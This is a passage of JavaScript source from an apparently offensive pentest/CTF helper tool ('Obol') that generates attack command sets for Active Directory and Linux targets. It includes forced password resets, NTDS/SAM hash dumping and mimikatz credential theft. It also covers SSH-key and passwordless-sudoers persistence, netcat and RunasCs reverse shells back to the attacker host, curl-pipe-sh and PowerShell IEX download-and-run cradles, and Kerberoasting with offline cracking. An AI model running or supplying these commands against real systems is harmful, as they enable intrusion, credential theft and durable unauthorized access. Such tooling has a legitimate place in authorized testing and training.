              { id: 'bloodyad-pass', label: 'bloodyAD', tool: 'bloodyAD', locus: 'remote', command: "bloodyAD " + bloodyAuth + " set password '{{target_user}}' 'ObolPass123!'" },
              { id: 'rpcclient-pass', label: 'rpcclient', tool: 'rpcclient', locus: 'remote', command: "rpcclient " + smbClientAuth + " " + target + " -c \"setuserinfo2 '{{target_user}}' 23 'ObolPass123!'\"" },
              { id: 'nxc-netuser', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x 'net user \"{{target_user}}\" ObolPass123! /domain'" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'persist-hash-dump',
        actionId: 'dcsync',
        title: 'Dump Permanent Hashes (NTDS.dit / SAM / LSA)',
        sub: 'Extracts NTLM hashes for offline persistence & Pass-the-Hash',
        locked: !(!isLinuxOnly && (isAdmin || hasDcsyncRights) && (hasSmb || isDc)),
        lockReason: isLinuxOnly ? 'Windows / AD Target Only' : (!(isAdmin || hasDcsyncRights) ? 'Needs Admin or DCSync Rights' : 'Port 445 Closed'),
        done: hasFact('loot.ntds') || hasFact('hash.krbtgt') || hasFact('loot.sam'),
        steps: [
          {
            id: 'hash-dump-step',
            label: 'Dump NTDS.dit or SAM Hashes',
            tool: 'impacket-secretsdump',
            locus: 'remote',
            done: hasFact('loot.ntds') || hasFact('hash.krbtgt') || hasFact('loot.sam'),
            note: 'Paste the secretsdump / NetExec output back into Obol to auto-populate all hashes.',
            variants: [
              { id: 'secretsdump-dc', label: 'secretsdump DC', tool: 'impacket-secretsdump', locus: 'remote', command: "impacket-secretsdump '" + impacketIdent + "'" + impacketAuthFlags + " -just-dc-ntlm" },
              { id: 'secretsdump-sam', label: 'secretsdump', tool: 'impacket-secretsdump', locus: 'remote', command: "impacket-secretsdump '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'nxc-lsassy', label: 'lsassy', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -M lsassy" },
              { id: 'nxc-ntds', label: 'nxc --ntds', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --ntds" },
              { id: 'nxc-sam', label: 'nxc --sam', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --sam --lsa" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'persist-linux-ssh',
        actionId: 'flag-hunt-linux',
        title: 'Linux SSH Key & Sudoers Persistence',
        sub: 'Maintains durable passwordless SSH & root access on Linux targets',
        locked: !((isLinux || !hasFact('os.windows')) && (hasLinShell || (hasSsh && hasCred))),
        lockReason: (hasFact('os.windows') && !isLinux) ? 'Linux Target Only' : 'Requires Linux Shell or SSH Credential',
        done: false,
        steps: [
          {
            id: 'linux-persist-step',
            label: 'Plant SSH Key or Sudoers Drop-In',
            tool: 'sh',
            locus: 'onhost',
            done: false,
            note: 'Guarantees instant re-entry over SSH even if application exploits rotate.',
            variants: [
              { id: 'user-ssh-key', label: 'User ~/.ssh', tool: 'sh', locus: 'onhost', command: "mkdir -p ~/.ssh && chmod 700 ~/.ssh && rm -f /tmp/.obol_uk /tmp/.obol_uk.pub && (ssh-keygen -t ed25519 -N '' -f /tmp/.obol_uk -q 2>/dev/null || ssh-keygen -t rsa -b 2048 -N '' -f /tmp/.obol_uk -q) && cat /tmp/.obol_uk.pub >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys && cat /tmp/.obol_uk && rm -f /tmp/.obol_uk /tmp/.obol_uk.pub" },
              { id: 'root-ssh-key', label: 'Root /root/.ssh', tool: 'sh', locus: 'onhost', command: "mkdir -p /root/.ssh && chmod 700 /root/.ssh && rm -f /tmp/.obol_rk /tmp/.obol_rk.pub && (ssh-keygen -t ed25519 -N '' -f /tmp/.obol_rk -q 2>/dev/null || ssh-keygen -t rsa -b 2048 -N '' -f /tmp/.obol_rk -q) && cat /tmp/.obol_rk.pub >> /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys && cat /tmp/.obol_rk && rm -f /tmp/.obol_rk /tmp/.obol_rk.pub" },
              { id: 'sudoers-obol', label: '/etc/sudoers.d/obol', tool: 'sh', locus: 'onhost', command: "echo '" + (user || 'obol') + " ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/obol && chmod 440 /etc/sudoers.d/obol" }
            ]
          }
        ]
      }, deckVariantSel)
    ];

    // Tab 4: Shares & File Transfer
    var smbAuthFlag = hasCred ? smbClientAuth : "-N";

    var shareChoices = [];
    function addShareChoice(s) {
      if (!s || /^(IPC\$|PRINT\$)$/i.test(s)) return;
      if (shareChoices.indexOf(s) < 0) shareChoices.push(s);
    }
    readableShares.forEach(addShareChoice);
    ['Users', 'SYSVOL', 'NETLOGON', 'C$', 'ADMIN$'].forEach(addShareChoice);
    var activeSmbShare = deckParams.smb_share || (customShares.length ? chosenShare : (shareChoices[0] || 'Users'));
    if (shareChoices.indexOf(activeSmbShare) < 0) shareChoices.unshift(activeSmbShare);

    var defaultRemoteFile = userShareRelPath || ((user || 'Public') + '\\Desktop\\user.txt');
    var rawRemoteFile = typeof deckParams.remote_file === 'string' ? deckParams.remote_file.trim() : '';
    var rawLocalFile = typeof deckParams.local_file === 'string' ? deckParams.local_file.trim() : '';
    var effRemoteFile = rawRemoteFile || (rawLocalFile ? rawLocalFile.split(/[\\\/]/).pop() : defaultRemoteFile);
    var effLocalFile = rawLocalFile || (effRemoteFile.split(/[\\\/]/).pop() || 'loot.bin');

    var smbPresets = [
      { id: 'user-flag', label: 'user.txt', share: 'Users', remote: defaultRemoteFile, local: 'user.txt' },
      { id: 'gpp-xml', label: 'Groups.xml', share: chosenShare || 'SYSVOL', remote: (domain || '{{domain}}') + '\\Policies\\{31B2F340-016D-11D2-945F-00C04FB984F9}\\Machine\\Preferences\\Groups\\Groups.xml', local: 'Groups.xml' },
      { id: 'winpeas', label: 'winPEASx64.exe', share: isAdmin ? 'C$' : activeSmbShare, remote: isAdmin ? 'Windows\\Temp\\winPEASx64.exe' : 'winPEASx64.exe', local: 'winPEASx64.exe' },
      { id: 'nc64', label: 'nc64.exe', share: isAdmin ? 'C$' : activeSmbShare, remote: isAdmin ? 'Windows\\Temp\\nc64.exe' : 'nc64.exe', local: 'nc64.exe' },
      { id: 'sharphound', label: 'SharpHound.exe', share: isAdmin ? 'C$' : activeSmbShare, remote: isAdmin ? 'Windows\\Temp\\SharpHound.exe' : 'SharpHound.exe', local: 'SharpHound.exe' }
    ];

    var STAGE_CATALOG = [
      { id: 'winPEASx64.exe', label: 'winPEASx64.exe', os: 'win', role: 'Win PrivEsc Enum', kaliSrc: '/usr/share/peass/winpeas/winPEASx64.exe', dst: 'C:\\Windows\\Temp\\winPEASx64.exe', smbDst: 'Windows\\Temp\\winPEASx64.exe', run: 'C:\\Windows\\Temp\\winPEASx64.exe' },
      { id: 'SharpHound.exe', label: 'SharpHound.exe', os: 'win', role: 'AD BloodHound Collector', kaliSrc: '/usr/share/sharphound/SharpHound.exe', dst: 'C:\\Windows\\Temp\\SharpHound.exe', smbDst: 'Windows\\Temp\\SharpHound.exe', run: 'C:\\Windows\\Temp\\SharpHound.exe -c All --zipfilename bh.zip' },
      { id: 'nc64.exe', label: 'nc64.exe', os: 'win', role: 'Reverse Shell Binary', kaliSrc: '/usr/share/windows-resources/binaries/nc.exe', dst: 'C:\\Windows\\Temp\\nc64.exe', smbDst: 'Windows\\Temp\\nc64.exe', run: 'C:\\Windows\\Temp\\nc64.exe ' + lhost + ' ' + lport + ' -e cmd.exe' },
      { id: 'ligolo-agent.exe', label: 'ligolo-agent.exe', os: 'win', role: 'Tunneling Agent', kaliSrc: '/opt/ligolo-ng/agent.exe', dst: 'C:\\Windows\\Temp\\agent.exe', smbDst: 'Windows\\Temp\\agent.exe', run: 'C:\\Windows\\Temp\\agent.exe -connect ' + lhost + ':11601 -ignore-cert' },
      { id: 'RunasCs.exe', label: 'RunasCs.exe', os: 'win', role: 'RunAs w/ Creds', kaliSrc: '/opt/RunasCs/RunasCs.exe', dst: 'C:\\Windows\\Temp\\RunasCs.exe', smbDst: 'Windows\\Temp\\RunasCs.exe', run: 'C:\\Windows\\Temp\\RunasCs.exe ' + activeUser + ' ' + (password || '{{password}}') + ' cmd.exe -r ' + lhost + ':' + lport },
      { id: 'GodPotato.exe', label: 'GodPotato.exe', os: 'win', role: 'SeImpersonate -> SYSTEM', kaliSrc: '/opt/Potato/GodPotato-NET4.exe', dst: 'C:\\Windows\\Temp\\GodPotato.exe', smbDst: 'Windows\\Temp\\GodPotato.exe', run: 'C:\\Windows\\Temp\\GodPotato.exe -cmd "cmd /c whoami"' },
      { id: 'PrintSpoofer64.exe', label: 'PrintSpoofer64.exe', os: 'win', role: 'SeImpersonate Pipe', kaliSrc: '/opt/PrintSpoofer/PrintSpoofer64.exe', dst: 'C:\\Windows\\Temp\\PrintSpoofer64.exe', smbDst: 'Windows\\Temp\\PrintSpoofer64.exe', run: 'C:\\Windows\\Temp\\PrintSpoofer64.exe -i -c cmd' },
      { id: 'PowerView.ps1', label: 'PowerView.ps1', os: 'win', role: 'AD PowerShell Recon', kaliSrc: '/usr/share/windows-resources/powersploit/Recon/PowerView.ps1', dst: 'C:\\Windows\\Temp\\PowerView.ps1', smbDst: 'Windows\\Temp\\PowerView.ps1', run: 'powershell -ep bypass -c ". C:\\Windows\\Temp\\PowerView.ps1; Get-NetDomain"' },
      { id: 'Rubeus.exe', label: 'Rubeus.exe', os: 'win', role: 'Kerberos Toolkit', kaliSrc: '/opt/SharpCollection/NetFramework_4.7_x64/Rubeus.exe', dst: 'C:\\Windows\\Temp\\Rubeus.exe', smbDst: 'Windows\\Temp\\Rubeus.exe', run: 'C:\\Windows\\Temp\\Rubeus.exe triage' },
      { id: 'mimikatz.exe', label: 'mimikatz.exe', os: 'win', role: 'LSASS & Tickets', kaliSrc: '/usr/share/windows-resources/mimikatz/x64/mimikatz.exe', dst: 'C:\\Windows\\Temp\\mimikatz.exe', smbDst: 'Windows\\Temp\\mimikatz.exe', run: 'C:\\Windows\\Temp\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"' },
      { id: 'linpeas.sh', label: 'linpeas.sh', os: 'lin', role: 'Linux PrivEsc Enum', kaliSrc: '/usr/share/peass/linpeas/linpeas.sh', dst: '/tmp/linpeas.sh', smbDst: 'linpeas.sh', run: 'chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh' },
      { id: 'pspy64', label: 'pspy64', os: 'lin', role: 'Cron & Process Monitor', kaliSrc: '/opt/pspy/pspy64', dst: '/tmp/pspy64', smbDst: 'pspy64', run: 'chmod +x /tmp/pspy64 && /tmp/pspy64' },
      { id: 'chisel', label: 'chisel', os: 'lin', role: 'SOCKS5 / Port Forward', kaliSrc: '/usr/bin/chisel', dst: '/tmp/chisel', smbDst: 'chisel', run: 'chmod +x /tmp/chisel && /tmp/chisel client ' + lhost + ':8000 R:socks' }
    ];
    var defaultStageId = isLinuxOnly ? 'linpeas.sh' : 'winPEASx64.exe';
    var selStageId = deckParams.stage_tool || defaultStageId;
    var activeStageTool = STAGE_CATALOG.filter(function (t) { return t.id === selStageId; })[0] || STAGE_CATALOG[0];
    var stageSmbShare = isAdmin ? 'C$' : activeSmbShare;
    var stageSmbPath = isAdmin ? activeStageTool.smbDst : activeStageTool.id;

    var sharesLanes = [
      pcMakeLane({
        id: 'shares-custom-gpp',
        actionId: 'smb-share-inventory',
        title: 'Recursive Share Listing & GPP XML Decrypt',
        sub: customShares.length ? ('Walks discovered share (' + chosenShare + ') that nxc -M gpp_password skips') : 'Walks readable shares for Group Policy XML & config files',
        locked: !(hasSmb && (hasReadableShare || hasCred)),
        lockReason: !hasPortScan && !hasSmb ? 'Run Nmap Scan First' : (!hasSmb ? 'Port 445 Closed' : 'Enumerate Shares or Add Cred First'),
        lockBadge: !hasPortScan && !hasSmb ? 'Needs Scan' : (!hasSmb ? 'Port 445 Off' : 'Needs Share'),
        done: hasGppCpass && hasCred,
        steps: [
          {
            id: 'list-share-recurse',
            label: 'Recursive List (' + chosenShare + ')',
            tool: 'smbclient',
            locus: 'remote',
            done: hasGppXml || hasGppCpass,
            note: 'Lists all nested directories and XML/config files on //' + target + '/' + chosenShare + '.',
            variants: [
              { id: 'smbclient-recurse', label: 'smbclient recurse; ls', tool: 'smbclient', locus: 'remote', command: "smbclient " + smbAuthFlag + " //" + target + "/" + chosenShare + " -c 'recurse; ls'" },
              { id: 'nxc-spider', label: 'nxc -M spider_plus', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + (hasCred ? nxcAuth : "-u '' -p ''") + " -M spider_plus" },
              { id: 'smbmap-recurse', label: 'smbmap -R', tool: 'smbmap', locus: 'remote', command: "smbmap -H " + target + " " + (hasCred ? smbmapAuth : "-u '' -p ''") + " -R " + chosenShare + " --depth 5" }
            ]
          },
          {
            id: 'pull-decrypt-gpp',
            label: 'Download *Groups.xml & Decrypt cpassword',
            tool: 'smbclient',
            locus: 'remote',
            done: hasGppCpass && hasCred,
            note: 'Bulk-downloads Groups.xml / Services.xml from any share and extracts cpassword (paste the output into Obol to auto-decrypt).',
            variants: [
              { id: 'smbclient-mget', label: 'smbclient + grep/decrypt', tool: 'smbclient', locus: 'remote', command: "smbclient " + smbAuthFlag + " //" + target + "/" + chosenShare + " -c 'prompt OFF; recurse ON; mget *Groups.xml *Services.xml *ScheduledTasks.xml *DataSources.xml' && grep -rn 'cpassword' ." + (hasGppCpass && gppCpassVal.indexOf('{{') < 0 ? (" && gpp-decrypt '" + gppCpassVal + "'") : "") },
              { id: 'impacket-gpp', label: 'GetGPPPasswords', tool: 'impacket-GetGPPPasswords', locus: 'remote', command: "impacket-GetGPPPasswords " + (hasCred ? ("'" + impacketIdent + "'" + impacketAuthFlags) : "-no-pass") + " " + target }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shares-file-pull',
        actionId: 'smb-share-inventory',
        title: 'Download / Upload Files Over SMB',
        sub: 'Port 445 · Share: ' + activeSmbShare + ' · Live Download (GET) & Upload (PUT)',
        locked: !(hasSmb && (hasReadableShare || hasCred)),
        lockReason: !hasPortScan && !hasSmb ? 'Run Nmap Scan First' : (!hasSmb ? 'Port 445 Closed' : 'Enumerate Shares or Add Cred First'),
        lockBadge: !hasPortScan && !hasSmb ? 'Needs Scan' : (!hasSmb ? 'Port 445 Off' : 'Needs Share'),
        done: false,
        steps: [
          {
            id: 'smb-transfer-step',
            label: 'SMB Transfer (' + activeSmbShare + ')',
            tool: 'smbclient',
            locus: 'remote',
            done: false,
            variantLabel: 'Mode:',
            note: 'Pick a Share or Quick File preset below, or type any Remote / Local path - the counterpart filename auto-fills and commands update live.',
            paramGroups: [
              {
                key: 'smb_share',
                label: 'Share:',
                active: activeSmbShare,
                options: shareChoices.map(function (s) { return { id: s, label: s }; })
              },
              {
                key: 'smb_preset',
                label: 'Quick File:',
                active: deckParams.smb_preset || '',
                options: smbPresets.map(function (p) {
                  return { id: p.id, label: p.label, sub: p.share, setParams: { smb_preset: p.id, smb_share: p.share, remote_file: p.remote, local_file: p.local } };
                })
              }
            ],
            fillInputs: [
              { key: 'remote_file', label: 'Remote Path on Share', value: rawRemoteFile, placeholder: effRemoteFile },
              { key: 'local_file', label: 'Local Kali Filename', value: rawLocalFile, placeholder: effLocalFile }
            ],
            variants: [
              { id: 'smbclient-get', label: 'GET (smbclient)', tool: 'smbclient', locus: 'remote', command: "smbclient " + smbAuthFlag + " //" + target + "/" + activeSmbShare + " -c 'get \"" + effRemoteFile + "\" \"" + effLocalFile + "\"'" },
              { id: 'smbclient-put', label: 'PUT (smbclient)', tool: 'smbclient', locus: 'remote', command: "smbclient " + smbAuthFlag + " //" + target + "/" + activeSmbShare + " -c 'put \"" + effLocalFile + "\" \"" + effRemoteFile + "\"'" },
              { id: 'nxc-get', label: 'GET (nxc)', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --share '" + activeSmbShare + "' --get-file '" + effRemoteFile + "' '" + effLocalFile + "'" },
              { id: 'nxc-put', label: 'PUT (nxc)', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --share '" + activeSmbShare + "' --put-file '" + effLocalFile + "' '" + effRemoteFile + "'" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shares-stage-tools',
        actionId: isLinuxOnly ? 'linux-enum' : 'windows-enum',
        title: 'Stage Tools from Kali (' + activeStageTool.label + ' + 12 More)',
        sub: 'Select any payload below -> Kali HTTP Server + Target Pull / SMB Push',
        locked: !(hasShell || (isAdmin && (hasSmb || hasWinrm)) || hasFact('smb.writable_share')),
        lockReason: !hasPortScan && !hasShell ? 'Run Nmap Scan First' : 'Requires Target Shell or Admin Exec',
        lockBadge: !hasPortScan && !hasShell ? 'Needs Scan' : 'Needs Shell',
        done: false,
        steps: [
          {
            id: 'stage-http-server',
            label: 'Stage ' + activeStageTool.label + ' on Kali',
            tool: 'python3',
            locus: 'remote',
            done: false,
            note: 'Copies ' + activeStageTool.label + ' (' + activeStageTool.role + ') into your current directory and serves it on port ' + (ctx.lhttp_port || '8000') + '.',
            paramGroups: [
              {
                key: 'stage_tool',
                label: 'Stage Tool:',
                active: activeStageTool.id,
                options: STAGE_CATALOG.map(function (t) {
                  return { id: t.id, label: t.label, sub: t.role };
                })
              }
            ],
            variants: [
              { id: 'http-prep', label: 'cp + http.server', tool: 'python3', locus: 'remote', command: "cp -f " + activeStageTool.kaliSrc + " ./" + activeStageTool.id + " 2>/dev/null; " + (parseInt(ctx.lhttp_port || '8000', 10) < 1024 ? 'sudo ' : '') + "python3 -m http.server " + (ctx.lhttp_port || '8000') },
              { id: 'http-simple', label: 'http.server only', tool: 'python3', locus: 'remote', command: "" + (parseInt(ctx.lhttp_port || '8000', 10) < 1024 ? 'sudo ' : '') + "python3 -m http.server " + (ctx.lhttp_port || '8000') },
              { id: 'smbserver', label: 'smbserver', tool: 'impacket-smbserver', locus: 'remote', command: "impacket-smbserver share . -smb2support" }
            ]
          },
          {
            id: 'stage-pull-target',
            label: 'Pull & Run ' + activeStageTool.label,
            tool: activeStageTool.os === 'lin' ? 'curl' : 'certutil',
            locus: 'onhost',
            done: false,
            variantLabel: 'Via:',
            note: 'Downloads ' + activeStageTool.label + ' from http://' + lhost + ':' + (ctx.lhttp_port || '8000') + '/' + activeStageTool.id + ' (or pushes via SMB) and runs it.',
            variants: (function(){ var _ib = !!(OBOL.ports && OBOL.ports.shouldPreferInBand(eng, facts, target)); var _arr = activeStageTool.os === 'lin' ? [
              { id: 'inband-b64-lin', label: 'In-Band (Base64)', tool: 'base64', locus: 'onhost', command: ["echo '<PASTE_B64>' | base64 -d | gunzip > ", activeStageTool.dst, " && ", activeStageTool.run].join('') },
              { id: 'curl-lin', label: 'curl -> /tmp', tool: 'curl', locus: 'onhost', command: "curl -sL http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + " -o " + activeStageTool.dst + " && " + activeStageTool.run },
              { id: 'wget-lin', label: 'wget -> /tmp', tool: 'wget', locus: 'onhost', command: "wget -q http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + " -O " + activeStageTool.dst + " && " + activeStageTool.run },
              { id: 'curl-pipe', label: 'curl | sh', tool: 'curl', locus: 'onhost', command: "curl -sL http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + " | sh" }
            ] : [
              { id: 'certutil-win', label: 'certutil', tool: 'certutil', locus: 'onhost', command: "certutil -urlcache -split -f http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + " " + activeStageTool.dst + " && " + activeStageTool.run },
              { id: 'iwr-win', label: 'iwr (PS)', tool: 'powershell', locus: 'onhost', command: "iwr -UseBasicParsing -Uri http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + " -OutFile " + activeStageTool.dst + "; " + activeStageTool.run },
              { id: 'iex-win', label: 'IEX (Mem)', tool: 'powershell', locus: 'onhost', command: "powershell -ep bypass -c \"IEX(New-Object Net.WebClient).DownloadString('http://" + lhost + ":" + (ctx.lhttp_port || '8000') + "/" + activeStageTool.id + "')\"" },
              { id: 'smbclient-put-stage', label: 'smbclient put', tool: 'smbclient', locus: 'remote', command: "smbclient " + smbAuthFlag + " //" + target + "/" + stageSmbShare + " -c 'put \"" + activeStageTool.id + "\" \"" + stageSmbPath + "\"'" },
              { id: 'nxc-put-stage', label: 'nxc --put-file', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --share '" + stageSmbShare + "' --put-file '" + activeStageTool.id + "' '" + stageSmbPath + "'" },
              { id: 'inband-b64-win', label: 'In-Band (Base64)', tool: 'powershell', locus: 'onhost', command: ["$b='<PASTE_B64>'; [IO.File]::WriteAll", "Bytes('", activeStageTool.dst, "',[Convert]::FromBase64", "String($b)); ", activeStageTool.run].join('') }
            ]; if (_ib) { _arr.sort(function(a,b){ return (/^inband/.test(b.id)?1:0) - (/^inband/.test(a.id)?1:0); }); } else { _arr.sort(function(a,b){ return (/^inband/.test(a.id)?1:0) - (/^inband/.test(b.id)?1:0); }); } return _arr; })()
          }
        ]
      }, deckVariantSel)
    ];

    // Tab 5: Cred & AD Ops
    var credopsLanes = [
      pcMakeLane({
        id: 'credops-kerberoast',
        actionId: 'crack-tgs',
        title: 'Kerberoasting (Request SPN Tickets -> Offline Crack)',
        sub: hasTgsHash
          ? (tgsCracked ? 'TGS hash captured & cracked into cleartext' : 'TGS hash captured (' + (tgsUsers.join(', ') || 'SPN') + ') -> Ready to crack offline')
          : 'Port 88 / 389 · Authenticated domain user (' + activeUser + ') can request SPN tickets',
        locked: !(hasCred && isDc),
        lockReason: !isDc ? 'Requires AD Domain Controller (Port 88 / 389)' : 'Requires Domain Credential',
        done: hasTgsHash && tgsCracked,
        steps: [
          {
            id: 'kerberoast-request',
            label: 'Request Kerberoast (TGS) Hashes',
            tool: 'impacket-GetUserSPNs',
            locus: 'remote',
            done: hasTgsHash,
            note: 'Queries LDAP for accounts with servicePrincipalName set and requests RC4/AES TGS tickets. Paste the $krb5tgs$ output back into Obol.',
            variants: [
              { id: 'getuserspns', label: 'GetUserSPNs', tool: 'impacket-GetUserSPNs', locus: 'remote', command: "impacket-GetUserSPNs '" + impacketIdent + "'" + impacketAuthFlags + " -dc-ip " + target + " -request -outputfile kerberoast.tgs" },
              { id: 'nxc-kerberoast', label: 'nxc --kerberoasting', tool: 'nxc', locus: 'remote', command: "nxc ldap " + target + " " + nxcBaseAuth + " --kerberoasting kerberoast.tgs" },
              { id: 'bloodyad-kerberoast', label: 'bloodyAD SPNs', tool: 'bloodyAD', locus: 'remote', command: "bloodyAD " + bloodyAuth + " get search --filter '(&(samAccountType=805306368)(servicePrincipalName=*))' --attr sAMAccountName,servicePrincipalName" }
            ]
          },
          {
            id: 'kerberoast-crack',
            label: 'Crack Kerberoast Ticket Offline',
            tool: 'hashcat',
            locus: 'remote',
            done: tgsCracked,
            needsPrevStepPaste: !hasTgsHash,
            note: hasTgsHash
              ? 'TGS ticket captured! Run Hashcat or John against rockyou.txt and paste the cracked line back into Obol.'
              : 'Waiting on Step 1: Run Step 1 and paste a $krb5tgs$ hash first before cracking.',
            variants: [
              { id: 'hashcat-13100', label: 'hashcat -m 13100', tool: 'hashcat', locus: 'remote', command: "hashcat -m 13100 kerberoast.tgs /usr/share/wordlists/rockyou.txt --force" },
              { id: 'john-tgs', label: 'john --format=krb5tgs', tool: 'john', locus: 'remote', command: "john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt kerberoast.tgs" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'credops-asreproast',
        actionId: 'crack-asrep',
        title: 'AS-REP Roasting (Request Pre-Auth Hashes -> Crack)',
        sub: hasAsrepHash
          ? (asrepCracked ? 'AS-REP hash captured & cracked' : 'AS-REP hash captured (' + (asrepUsers.join(', ') || 'account') + ') -> Ready to crack offline')
          : (hasCred ? 'Port 88 · Authenticated LDAP query for DONT_REQ_PREAUTH accounts' : 'Port 88 · Checks discovered usernames for DONT_REQ_PREAUTH'),
        locked: !isDc || !(hasCred || hasUserList),
        lockReason: !isDc ? 'Requires AD Domain Controller (Port 88 / 389)' : 'Requires Domain Credential or Discovered User List (users.txt)',
        done: hasAsrepHash && asrepCracked,
        steps: [
          {
            id: 'asrep-request',
            label: 'Request AS-REP Hashes',
            tool: 'impacket-GetNPUsers',
            locus: 'remote',
            done: hasAsrepHash,
            note: hasCred
              ? 'Uses your domain credential to query LDAP for UF_DONT_REQUIRE_PREAUTH accounts and extract $krb5asrep$ hashes.'
              : 'Tests discovered usernames in users.txt for Kerberos pre-authentication disabled.',
            variants: [
              { id: 'getnpusers', label: 'GetNPUsers', tool: 'impacket-GetNPUsers', locus: 'remote', command: hasCred ? ("impacket-GetNPUsers '" + impacketIdent + "'" + impacketAuthFlags + " -dc-ip " + target + " -request -format hashcat -outputfile asrep.hashes") : ("impacket-GetNPUsers " + (domain || '{{domain}}') + "/ -dc-ip " + target + " -usersfile users.txt -format hashcat -outputfile asrep.hashes") },
              { id: 'nxc-asrep', label: 'nxc --asreproast', tool: 'nxc', locus: 'remote', command: "nxc ldap " + target + " " + (hasCred ? nxcAuth : "-u users.txt -p ''") + " --asreproast asrep.hashes" }
            ]
          },
          {
            id: 'asrep-crack',
            label: 'Crack AS-REP Hash Offline',
            tool: 'hashcat',
            locus: 'remote',
            done: asrepCracked,
            needsPrevStepPaste: !hasAsrepHash,
            note: hasAsrepHash
              ? 'AS-REP hash captured! Crack $krb5asrep$23$ offline with Hashcat or John and paste the result.'
              : 'Waiting on Step 1: Only run this if Step 1 returns a $krb5asrep$ hash.',
            variants: [
              { id: 'hashcat-18200', label: 'hashcat -m 18200', tool: 'hashcat', locus: 'remote', command: "hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt --force" },
              { id: 'john-asrep', label: 'john --format=krb5asrep', tool: 'john', locus: 'remote', command: "john --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt asrep.hashes" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'credops-ldap-enum',
        actionId: 'ad-enum',
        title: 'AD User, Group & SPN Enumeration (RID Brute / LDAP)',
        sub: hasUserList ? 'Domain user list enumerated in Loot' : 'Builds users.txt & discovers service accounts over SMB / LDAP',
        locked: !((isDc || hasSmb) && (hasCred || hasReadableShare || hasFact('smb.null_session') || hasFact('ad.anonymous_bind') || hasUserList)),
        lockReason: !(isDc || hasSmb) ? (!hasPortScan ? 'Run Nmap Scan First' : 'Requires SMB (445) or LDAP (389)') : 'Requires Anonymous Session or Credential',
        lockBadge: !(isDc || hasSmb) ? (!hasPortScan ? 'Needs Scan' : 'Port 445 Off') : 'Needs Session',
        done: hasUserList,
        steps: [
          {
            id: 'ldap-user-enum-step',
            label: 'Enumerate Domain Users',
            tool: 'nxc',
            locus: 'remote',
            done: hasUserList,
            note: 'Enumerates valid domain accounts (for AS-REP roasting / spraying) and checks user description fields for leaked passwords.',
            variants: [
              { id: 'nxc-rid-brute', label: 'nxc smb --rid-brute', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + (hasCred ? nxcAuth : "-u '' -p ''") + " --rid-brute" },
              { id: 'nxc-ldap-users', label: 'nxc ldap --users', tool: 'nxc', locus: 'remote', command: "nxc ldap " + target + " " + (hasCred ? nxcAuth : "-u '' -p ''") + " --users" },
              { id: 'nxc-pass-pol', label: 'nxc smb --pass-pol', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + (hasCred ? nxcAuth : "-u '' -p ''") + " --pass-pol" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'credops-acl-bh',
        actionId: 'bloodhound-collect',
        title: 'AD ACL Audit & BloodHound Collection',
        sub: hasAclLead ? 'Outbound ACL / BloodHound path discovered' : 'Finds GenericAll / WriteDacl / ForceChangePassword edges',
        locked: !(hasCred && isDc),
        lockReason: !isDc ? 'Requires AD Domain Controller (Port 88 / 389)' : 'Requires Domain Credential',
        done: hasAclLead || hasBhCollected,
        steps: [
          {
            id: 'acl-bh-collect',
            label: 'Audit ACLs / Collect BloodHound',
            tool: 'bloodyAD',
            locus: 'remote',
            done: hasAclLead || hasBhCollected,
            note: 'Finds outbound ACL permissions held by ' + activeUser + ' or collects the full BloodHound graph.',
            variants: [
              { id: 'bloodyad-writable', label: 'bloodyAD writable', tool: 'bloodyAD', locus: 'remote', command: "bloodyAD " + bloodyAuth + " get writable" },
              { id: 'bh-python', label: 'bloodhound-py', tool: 'bloodhound-python', locus: 'remote', command: "bloodhound-python -d " + (domain || '{{domain}}') + " -u '" + activeUser + "' " + (useHashAuth ? ("--hashes :" + activeHash) : ("-p '" + (password || '{{password}}') + "'")) + " -ns " + target + " -c All --zip" },
              { id: 'nxc-bh', label: 'nxc --bloodhound', tool: 'nxc', locus: 'remote', command: "nxc ldap " + target + " " + nxcAuth + " --bloodhound -c All --dns-server " + target }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'credops-validate',
        actionId: 'lateral-exec',
        title: 'Validate Credential Across Services (SMB / WinRM / LDAP / MSSQL / SSH / RDP)',
        sub: 'Tests ' + activeUser + ' reuse & checks for Pwn3d! admin privileges',
        locked: !(hasCred && (hasPortScan || hasSmb || hasWinrm || hasLdap || hasSsh || hasRdp)),
        lockReason: !hasCred ? 'Requires Credential' : 'Run Nmap Scan First',
        done: hasFact('credential.validated') && isAdmin,
        steps: [
          {
